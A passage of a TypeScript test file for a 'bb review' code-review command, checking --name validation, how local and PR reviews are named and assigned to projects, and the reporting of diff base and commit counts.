  expect((await store.getReview(key))?.name).toBe("Fix flow");
  expect((await review("--name", "")).stdout).toContain("\nRemoved your name for the review.");
  expect((await store.getReview(key))?.name).toBeNull();
});

test("--name takes text once, up to a review name's length, and a review's own agent can't rename its review", async () => {
  const { bb, store } = host();
  const review = (argv: string[], ownReview?: string) => runReviewCommand({ bb, store, gh }, [url, ...argv], { projectId: "p1", threadId: "assistant-7" }, ownReview);
  expect(await review(["--name"])).toEqual({ exitCode: 2, stderr: "--name requires text, given once. Pass '' to go back to the PR's title or the ref." });
  expect(await review(["--name", "a", "--name", "b"])).toMatchObject({ exitCode: 2 });
  expect(await review(["--name", "x".repeat(121)])).toEqual({ exitCode: 2, stderr: "--name is limited to 120 characters." });
  expect(await review(["--name", "Mine"], key)).toEqual({ exitCode: 2, stderr: "A review's own agent can't rename the review." });
  expect(await store.listReviews()).toEqual([]);
});

test("a local review's start names it by its repository, from its project's remote, and its branch", async () => {
  const { bb } = createFakePluginHost({ pluginId: "code-review-workspace", sdk: {
    threads: { spawn: async () => ({ id: "th_1" }), wait: async () => {}, archive: async () => {}, stop: async () => {} },
    projects: { list: async () => [{ id: "p1", kind: "standard", name: "web", gitRemoteUrl: "https://github.com/acme/web.git" }] },
  } });
  const store = testStore(bb);
  vi.mocked(gh.runGit).mockResolvedValueOnce({ stdout: "--- a/a.ts\n+++ b/a.ts\n@@ -1 +1 @@\n-o\n+n\n", stderr: "", code: 0 });
  const res = await runReviewCommand({ bb, store, gh }, ["main...feat/x"], { projectId: "p1", cwd: process.cwd() });
  const local = (await store.listReviews())[0]!;
  expect(res.stdout).toMatch(new RegExp(`^Review started for web:feat/x \\(${local.targetKey}\\)\\. `));
});

test("bb review of a PR from another project's thread puts the review in the repo's project", async () => {
  const { bb } = createFakePluginHost({ pluginId: "code-review-workspace", sdk: {
    projects: { list: async () => [{ id: "proj_personal", kind: "personal", gitRemoteUrl: null, sources: [] }, { id: "proj_web", kind: "standard", gitRemoteUrl: "git@github.com:acme/web.git", sources: [] }] },
    threads: { spawn: async () => ({ id: "th_1" }), wait: async () => {}, archive: async () => {}, stop: async () => {} },
  } });
  const store = testStore(bb);
  expect(await runReviewCommand({ bb, store, gh }, [url], { projectId: "proj_personal", cwd: laptop })).toMatchObject({ exitCode: 0 });
  expect((await store.getReview(key))?.projectId).toBe("proj_web");
});

test("bb review of a local ref says what its diff is against", async () => {
  const { bb, store } = host();
  vi.mocked(gh.runGit)
    .mockResolvedValueOnce({ stdout: "--- a/a.ts\n+++ b/a.ts\n@@ -1 +1 @@\n-o\n+n\n", stderr: "", code: 0 })
    .mockResolvedValueOnce({ stdout: "4\n", stderr: "", code: 0 });
  const res = await runReviewCommand({ bb, store, gh }, ["feat/x", "--base", "origin/main"], { projectId: "p1", cwd: process.cwd() });
  expect(res.stdout).toContain("Diff: 4 commits, 1 file vs origin/main (chosen)");
  expect(vi.mocked(gh.runGit).mock.calls.at(-1)![0]).toEqual(["rev-list", "--count", "origin/main..feat/x", "--"]);
});
